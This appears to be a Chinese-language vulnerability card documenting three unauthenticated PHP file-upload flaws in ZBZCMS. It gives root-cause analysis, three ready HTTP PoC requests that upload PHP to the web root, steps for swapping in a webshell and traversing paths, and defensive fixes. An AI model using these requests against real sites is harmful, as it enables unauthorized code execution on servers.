---
id: web-generic-file-upload-zbzcms-three-unauth-upload-php-webshell
title: ZBZCMS 三处未授权任意文件上传：admin/ajax.php youad_pic、include/up.php run=file、zbzedit/php/zbz.php run=uptxt 按上传名保留 .php 后缀落 Web 目录
type: scenario
domain: web
path: web/generic/file-upload
technique: zbzcms-three-unauth-php-upload
aliases:
- ZBZCMS 任意文件上传
- 某CMS 任意文件上传
- youad_pic 上传
- up.php run=file 上传
- zbz.php run=uptxt 上传
- move_uploaded_file 任意扩展名
tags:
- php
- cms
- zbzcms
- file-upload
- webshell
- unauth
- rce
- source-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T02:01:44+08:00'
  notes: 已对照原文与26张图核对：三处上传（admin/ajax.php run=youad_pic 图21/22、cms/cms/include/up.php run=file 图23/24、zbzedit/php/zbz.php run=uptxt 图25/26）均为未带登录 Cookie 的 multipart 请求，move_uploaded_file 落 Web 目录后 1.php 解析执行。核对时修正：youad_pic 响应相对路径为 ../../upload/（原卡多写一层）；up.php 实际 URL 为 /cms/cms/include/up.php，且原文请求无 filename=1 参数（PoC 已按原文去掉）；截图后两个响应分别为 ["file1646548411upfile.php"] 与 ["..\up1646548570_upfile.php"]。未验证点：未本地复现；frontmatter 无 sources/source_url。
---

## 一句话结论

ZBZCMS 有三处未做鉴权与扩展名/内容校验的上传点：`cms/cms/admin/ajax.php?run=youad_pic`、`cms/cms/include/up.php?run=file`（path/filename 可控）、`cms/cms/zbzedit/php/zbz.php?run=uptxt`（path 与扩展名可控），都把浏览器上传的文件用 `move_uploaded_file` 落到 Web 目录并保留 `.php` 后缀（文件名形如 `<时间戳>_upfile.php`）；上传 `<?php phpinfo();?>` 后直接访问即执行，构成未授权 getshell。

## 原理

- **三处实现共同点**：
  - `admin/ajax.php` 的 `run=youad_pic` 分支处理 `$_FILES`，把文件移动/保存到上传目录，响应返回相对路径 `../../upload/<时间戳>_upfile.php`；未见登录校验。
  - `include/up.php` 的 `run=file` 分支从 GET 取 `path` 与 `filename`，`is_dir($path) OR mkdir(...)` 建目录后 `move_uploaded_file($tmp_name,$path)`；`filename==1` 时直接用原始文件名，否则用 `time().$k.hz($name)`，`hz()` 只处理后缀/重命名而不把 `.php` 改成不可执行扩展名。
  - `zbzedit/php/zbz.php` 的 `run=uptxt` 分支：`$data_pic_name==0` 时用 `explode('.', $arr['name'])` 取最后一段作为后缀，`$pathurl=$path.time().'_'.$i.'.'.$houzhui`；否则 `$pathurl=$path.$arr['name']`。扩展名完全来自上传文件名。
- **为什么能执行**：保存路径位于 Web 根内（`upload/` 或 GET `path` 指定目录），文件名最终仍以 `.php` 结尾（`_upfile.php`），Nginx+PHP-FPM 会解析；文章上传 `1.php`（Content-Type 伪装 image/jpeg，内容 `<?php phpinfo();?>`）后访问 `/cms/upload/1646548158_upfile.php` 得到 PHP 7.3.4 phpinfo。
- **为什么是未授权**：三个请求均未携带登录 Cookie，接口也没有会话校验；`up.php`/`ajax.php` 属于前端公共上传/编辑器接口，直接暴露。
- **path 可控的扩展面**：`up.php`/`zbz.php` 的 `path` 来自 GET，可 `../` 穿越或指定绝对路径，把文件写到模板、脚本目录等任意可写位置；`filename`/原始名可控还可覆盖已有文件。

## 触发条件

- 目标为 ZBZCMS，三个上传接口之一可未授权访问；
- Web 进程对目标目录可写；
- 服务器按扩展名解析 PHP（默认）。

## 利用步骤

1. 任选一个上传点，multipart 提交 `filename=1.php`、内容为 `<?php phpinfo();?>`（Content-Type 可伪装 `image/jpeg`）。
2. 从响应取保存路径（如 `../../upload/1646548158_upfile.php`、`["file1646548411upfile.php"]`、`["..\\up1646548570_upfile.php"]`）。
3. 访问对应 URL 确认 PHP 执行；替换内容为一句话木马或更隐蔽的 payload 即 getshell。
4. 通过 `path` 参数把文件写到更深/其它目录，或用 `filename` 覆盖目标文件（受权限限制）。

## PoC

```http
POST /cms/cms/admin/ajax.php?run=youad_pic HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryxnVTZXVCr70tPscQ

------WebKitFormBoundaryxnVTZXVCr70tPscQ
Content-Disposition: form-data; name="upfile"; filename="1.php"
Content-Type: image/jpeg

<?php phpinfo();?>
------WebKitFormBoundaryxnVTZXVCr70tPscQ--
```

```http
POST /cms/cms/include/up.php?run=file&path=file HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryxnVTZXVCr70tPscQ

------WebKitFormBoundaryxnVTZXVCr70tPscQ
Content-Disposition: form-data; name="upfile"; filename="1.php"
Content-Type: image/jpeg

<?php phpinfo();?>
------WebKitFormBoundaryxnVTZXVCr70tPscQ--
```

```http
POST /cms/cms/zbzedit/php/zbz.php?run=uptxt HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryxnVTZXVCr70tPscQ

------WebKitFormBoundaryxnVTZXVCr70tPscQ
Content-Disposition: form-data; name="upfile"; filename="1.php"
Content-Type: image/jpeg

<?php phpinfo();?>
------WebKitFormBoundaryxnVTZXVCr70tPscQ--
```

文章实测：第一个接口返回 `../../upload/1646548158_upfile.php` 并访问到 phpinfo；后两个分别返回 `["file1646548411upfile.php"]`、`["..\\up1646548570_upfile.php"]`。

## 变体与关联

- **同 CMS 未授权文件写入/删除**：`run_ajax.php` 的 `wenjian_edit` 可直接写任意路径（[[web-php-rce-zbzcms-run-ajax-wenjian-edit-file-write]]）；`up.php` 的 `run=del` 可删任意文件（[[web-php-zbzcms-up-php-run-del-arbitrary-file-delete]]）。
- **通用上传缺陷**：扩展名取自原始文件名、只校验 Content-Type、上传目录在 Web 根内且可解析 PHP，是 CMS 上传 getshell 的典型三要素。

## 检测与防御

- 上传接口统一鉴权；扩展名白名单（只允许图片/文档）并服务端重命名，禁止使用原始文件名与用户可控路径；
- 校验文件真实内容（finfo/图像重编码），上传目录设置为不可执行（Nginx `location ~ \.php$ { deny; }`）或移出 Web 根；
- `move_uploaded_file` 前 `realpath` 限制目标目录；WAF 检测 multipart 中 `.php` 文件名与 `<?php` 内容。
